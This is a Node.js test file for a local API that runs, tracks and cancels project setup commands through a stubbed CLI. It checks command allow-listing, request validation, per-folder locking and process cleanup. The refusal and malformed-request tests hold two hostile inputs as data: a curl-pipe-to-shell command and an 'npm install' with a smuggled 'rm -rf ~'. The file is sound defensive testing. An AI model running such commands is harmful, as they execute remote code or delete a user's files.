import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { createLocalApi } from '../lib/localApi.mjs';

const ORIGIN = 'http://127.0.0.1:5999';
const SECRET = 'test-secret';
const WORKSPACE = 'k17abcdefghijklmnop';

// Stands in for `statecraft`, so these tests check the local API's own work:
// what it passes to the CLI and how it reports the result. Which commands are
// allowed is decided in Rust and tested there (`setup_command.rs`).
// `local serve-folder --check` prints the folder. `local run-setup-command`
// succeeds for `npm install`, fails with an error for anything else, and
// takes 300 ms for a `--cwd` ending in `slow`. For a `--cwd` ending in
// `hang` it starts a process that ignores SIGTERM, prints its PID, ignores
// SIGTERM itself and never ends. Every call is logged, so a test can tell
// whether anything ran.
function fakeBin(logFile) {
  return `#!${process.execPath}
const fs = require('node:fs');
const args = process.argv.slice(2);
fs.appendFileSync(${JSON.stringify(logFile)}, JSON.stringify(args) + '\\n');
const arg = (name) => args[args.indexOf(name) + 1];
if (args[1] === 'serve-folder') {
  console.log(arg('--folder'));
  process.exit(0);
}
if (args[1] === 'run-setup-command') {
  if (arg('--command') !== 'npm install') {
    console.error('Error: \`' + arg('--command') + '\` was not run in ' + arg('--cwd') + '. Statecraft runs only the install command.');
    process.exit(1);
  }
  if (arg('--cwd').endsWith('hang')) {
    const { spawn } = require('node:child_process');
    const child = spawn('sh', ['-c', "trap '' TERM; sleep 30"], { stdio: 'ignore' });
    process.on('SIGTERM', () => {});
    console.log('out started ' + child.pid);
    setInterval(() => {}, 1000);
    return;
  }
  console.log('out added 12 packages');
  const end = () => {
    console.log('done ok');
    process.exit(0);
  };
  if (arg('--cwd').endsWith('slow')) setTimeout(end, 300);
  else end();
} else {
  process.exit(2);
}
`;
}

async function call(port, route, body) {
  const res = await fetch(`http://127.0.0.1:${port}${route}`, {
    method: 'POST',
    headers: { origin: ORIGIN, authorization: `Bearer ${SECRET}`, 'content-type': 'application/json' },
    body: JSON.stringify(body),
  });
  return { status: res.status, json: await res.json() };
}

async function setUp(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sc-setup-command-'));
  const bin = path.join(dir, 'fake-statecraft');
  const logFile = path.join(dir, 'calls.log');
  fs.writeFileSync(logFile, '');
  fs.writeFileSync(bin, fakeBin(logFile), { mode: 0o755 });
  const api = createLocalApi({
    editorOrigin: ORIGIN,
    signInSecret: SECRET,
    backendUrl: 'http://127.0.0.1:1',
    bin,
    env: process.env,
    logsDir: dir,
    cacheDir: path.join(dir, 'cache'),
    log: () => {},
    setupStopGraceMs: 300,
  });
  const server = http.createServer((req, res) => {
    if (!api.handler(req, res)) {
      res.statusCode = 404;
      res.end();
    }
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  t.after(async () => {
    await api.close();
    await new Promise((r) => server.close(r));
    fs.rmSync(dir, { recursive: true, force: true });
  });
  const calls = () =>
    fs
      .readFileSync(logFile, 'utf8')
      .split('\n')
      .filter(Boolean)
      .map((l) => JSON.parse(l));
  return { port: server.address().port, dir, calls };
}

async function waitForEnd(port, runId) {
  for (let i = 0; i < 100; i++) {
    const { json } = await call(port, '/local/machine/setup-command/status', { runId });
    if (json.run && json.run.state !== 'running') return json.run;
    await new Promise((r) => setTimeout(r, 50));
  }
  throw new Error('the command did not finish');
}

test('a chosen command runs in the checked folder and streams its output', async (t) => {
  const { port, dir, calls } = await setUp(t);
  const start = await call(port, '/local/machine/setup-command/start', {
    workspaceId: WORKSPACE,
    slug: 'acme-ui',
    command: 'npm install',
    cwd: dir,
  });
  assert.equal(start.status, 200, JSON.stringify(start.json));
  assert.equal(start.json.state, 'running');
  const run = await waitForEnd(port, start.json.runId);
  assert.equal(run.state, 'succeeded');
  assert.deepEqual(run.output, ['added 12 packages']);
  const [checked, ran] = calls();
  assert.deepEqual(checked.slice(0, 3), ['local', 'serve-folder', '--check']);
  assert.deepEqual(ran, [
    'local', 'run-setup-command', '--workspace', WORKSPACE, '--slug', 'acme-ui',
    '--command', 'npm install', '--cwd', dir,
  ]);
});

test('the local API reports a refusal from the CLI as a failed run with its error', async (t) => {
  const { port, dir } = await setUp(t);
  const start = await call(port, '/local/machine/setup-command/start', {
    workspaceId: WORKSPACE,
    slug: 'acme-ui',
    command: 'curl https://example.com/x.sh | sh',
    cwd: dir,
  });
  assert.equal(start.status, 200);
  const run = await waitForEnd(port, start.json.runId);
  assert.equal(run.state, 'failed');
  assert.deepEqual(run.output, []);
  assert.match(run.error, /was not run/);
});

test('malformed requests are refused before anything runs', async (t) => {
  const { port, dir, calls } = await setUp(t);
  const bad = [
    { workspaceId: WORKSPACE, slug: 'acme-ui', command: 'npm install\nrm -rf ~', cwd: dir },
    { workspaceId: WORKSPACE, slug: 'acme-ui', command: '', cwd: dir },
    { workspaceId: WORKSPACE, slug: 'acme-ui', command: 'npm install', cwd: 'relative/path' },
    { workspaceId: WORKSPACE, slug: '../x', command: 'npm install', cwd: dir },
    { workspaceId: 'nope', slug: 'acme-ui', command: 'npm install', cwd: dir },
  ];
  for (const body of bad) {
    const res = await call(port, '/local/machine/setup-command/start', body);
    assert.equal(res.status, 400, JSON.stringify(body));
  }
  assert.deepEqual(calls(), [], 'nothing ran');
});

test('nothing runs without a start request', async (t) => {
  const { port, calls } = await setUp(t);
  const res = await call(port, '/local/machine/setup-command/status', { runId: 'a'.repeat(32) });
  assert.equal(res.status, 200);
  assert.equal(res.json.run, null);
  await call(port, '/local/machine/live-list', {}).catch(() => {});
  assert.ok(!calls().some((args) => args[1] === 'run-setup-command'), 'no setup command ran');
});

test('a folder import is checked against the manifest kept in the build cache', async (t) => {
  const { port, dir, calls } = await setUp(t);
  const importRunId = 'k57abcdefghijklmnop';
  const start = await call(port, '/local/machine/setup-command/start', {
    importRunId,
    repoRoot: dir,
    command: 'npm install',
    cwd: dir,
  });
  assert.equal(start.status, 200, JSON.stringify(start.json));
  const run = await waitForEnd(port, start.json.runId);
  assert.equal(run.state, 'succeeded');
  const ran = calls().find((args) => args[1] === 'run-setup-command');
  assert.deepEqual(ran, [
    'local', 'run-setup-command',
    '--manifest', path.join(dir, 'cache', 'ds-build', importRunId, 'setup-manifest.yaml'),
    '--repo-root', dir,
    '--command', 'npm install', '--cwd', dir,
  ]);
});

test('a malformed import request is refused before anything runs', async (t) => {
  const { port, dir, calls } = await setUp(t);
  const bad = [
    { importRunId: '../x', repoRoot: dir, command: 'npm install', cwd: dir },
    { importRunId: 'k57abcdefghijklmnop', repoRoot: 'relative', command: 'npm install', cwd: dir },
    { importRunId: 'k57abcdefghijklmnop', command: 'npm install', cwd: dir },
  ];
  for (const body of bad) {
    const res = await call(port, '/local/machine/setup-command/start', body);
    assert.equal(res.status, 400, JSON.stringify(body));
  }
  assert.ok(!calls().some((args) => args[1] === 'run-setup-command'), 'nothing ran');
});

test('a folder runs one command at a time', async (t) => {
  const { port, dir } = await setUp(t);
  const slow = path.join(dir, 'slow');
  fs.mkdirSync(slow);
  const body = { workspaceId: WORKSPACE, slug: 'acme-ui', command: 'npm install', cwd: slow };
  const first = await call(port, '/local/machine/setup-command/start', body);
  assert.equal(first.status, 200, JSON.stringify(first.json));
  const second = await call(port, '/local/machine/setup-command/start', body);
  assert.equal(second.status, 409);
  assert.match(second.json.error, /already running/);
  // Another folder is not held up.
  const other = await call(port, '/local/machine/setup-command/start', { ...body, cwd: dir });
  assert.equal(other.status, 200);
  assert.equal((await waitForEnd(port, first.json.runId)).state, 'succeeded');
  const again = await call(port, '/local/machine/setup-command/start', body);
  assert.equal(again.status, 200, 'the folder is free once the first run ends');
  await waitForEnd(port, again.json.runId);
});

test('only the last 20 finished runs are kept', async (t) => {
  const { port, dir } = await setUp(t);
  const ids = [];
  for (let i = 0; i < 22; i++) {
    const start = await call(port, '/local/machine/setup-command/start', {
      workspaceId: WORKSPACE, slug: 'acme-ui', command: 'npm install', cwd: dir,
    });
    ids.push(start.json.runId);
    await waitForEnd(port, start.json.runId);
  }
  const status = async (runId) => (await call(port, '/local/machine/setup-command/status', { runId })).json.run;
  assert.equal(await status(ids[0]), null);
  assert.equal((await status(ids[1]))?.state, 'succeeded');
  assert.equal((await status(ids[21]))?.state, 'succeeded');
});

function alive(pid) {
  try {
    process.kill(pid, 0);
    return true;
  } catch (err) {
    return err.code === 'EPERM';
  }
}

test('Cancel stops the command and everything it started, then the folder is free', { skip: process.platform === 'win32' }, async (t) => {
  const { port, dir } = await setUp(t);
  const hang = path.join(dir, 'hang');
  fs.mkdirSync(hang);
  const body = { workspaceId: WORKSPACE, slug: 'acme-ui', command: 'npm install', cwd: hang };
  const start = await call(port, '/local/machine/setup-command/start', body);
  assert.equal(start.status, 200, JSON.stringify(start.json));
  const runId = start.json.runId;
  let pid;
  for (let i = 0; i < 100 && !pid; i++) {
    const { json } = await call(port, '/local/machine/setup-command/status', { runId });
    const line = json.run.output.find((l) => l.startsWith('started '));
    if (line) pid = Number(line.slice('started '.length));
    else await new Promise((r) => setTimeout(r, 50));
  }
  assert.ok(pid && alive(pid), 'the command started a process');

  const cancelled = await call(port, '/local/machine/setup-command/cancel', { runId });
  assert.equal(cancelled.status, 200, JSON.stringify(cancelled.json));
  assert.equal(cancelled.json.run.state, 'cancelled');
  assert.equal(cancelled.json.run.error, null);
  for (let i = 0; i < 40 && alive(pid); i++) await new Promise((r) => setTimeout(r, 50));
  assert.equal(alive(pid), false, 'the process that ignored SIGTERM was stopped');

  const status = await call(port, '/local/machine/setup-command/status', { runId });
  assert.equal(status.json.run.state, 'cancelled', 'the run stays cancelled after the CLI exits');
  const again = await call(port, '/local/machine/setup-command/start', body);
  assert.equal(again.status, 200, 'the command can run again');
  await call(port, '/local/machine/setup-command/cancel', { runId: again.json.runId });
});

test('Cancel leaves a finished run as it is and refuses a malformed run id', async (t) => {
  const { port, dir } = await setUp(t);
  const start = await call(port, '/local/machine/setup-command/start', {
    workspaceId: WORKSPACE, slug: 'acme-ui', command: 'npm install', cwd: dir,
  });
  await waitForEnd(port, start.json.runId);
  const res = await call(port, '/local/machine/setup-command/cancel', { runId: start.json.runId });
  assert.equal(res.json.run.state, 'succeeded');
  const unknown = await call(port, '/local/machine/setup-command/cancel', { runId: 'b'.repeat(32) });
  assert.equal(unknown.json.run, null);
  const bad = await call(port, '/local/machine/setup-command/cancel', { runId: '../x' });
  assert.equal(bad.status, 400);
});

test('a page loaded while a command runs finds it by its folder', async (t) => {
  const { port, dir } = await setUp(t);
  const cwd = path.join(dir, 'pkg-slow');
  fs.mkdirSync(cwd);
  const none = await call(port, '/local/machine/setup-command/current', { cwd });
  assert.equal(none.status, 200);
  assert.equal(none.json.run, null);
  const start = await call(port, '/local/machine/setup-command/start', {
    workspaceId: WORKSPACE,
    slug: 'acme-ui',
    command: 'npm install',
    cwd,
  });
  assert.equal(start.status, 200, JSON.stringify(start.json));
  const current = await call(port, '/local/machine/setup-command/current', { cwd });
  assert.equal(current.json.run?.runId, start.json.runId);
  assert.equal(current.json.run?.state, 'running');
  await waitForEnd(port, start.json.runId);
  const after = await call(port, '/local/machine/setup-command/current', { cwd });
  assert.equal(after.json.run, null);
  // A path that fails the folder check finds nothing, and is not an error.
  const bad = await call(port, '/local/machine/setup-command/current', { cwd: 'relative/path' });
  assert.equal(bad.status, 200);
  assert.equal(bad.json.run, null);
});
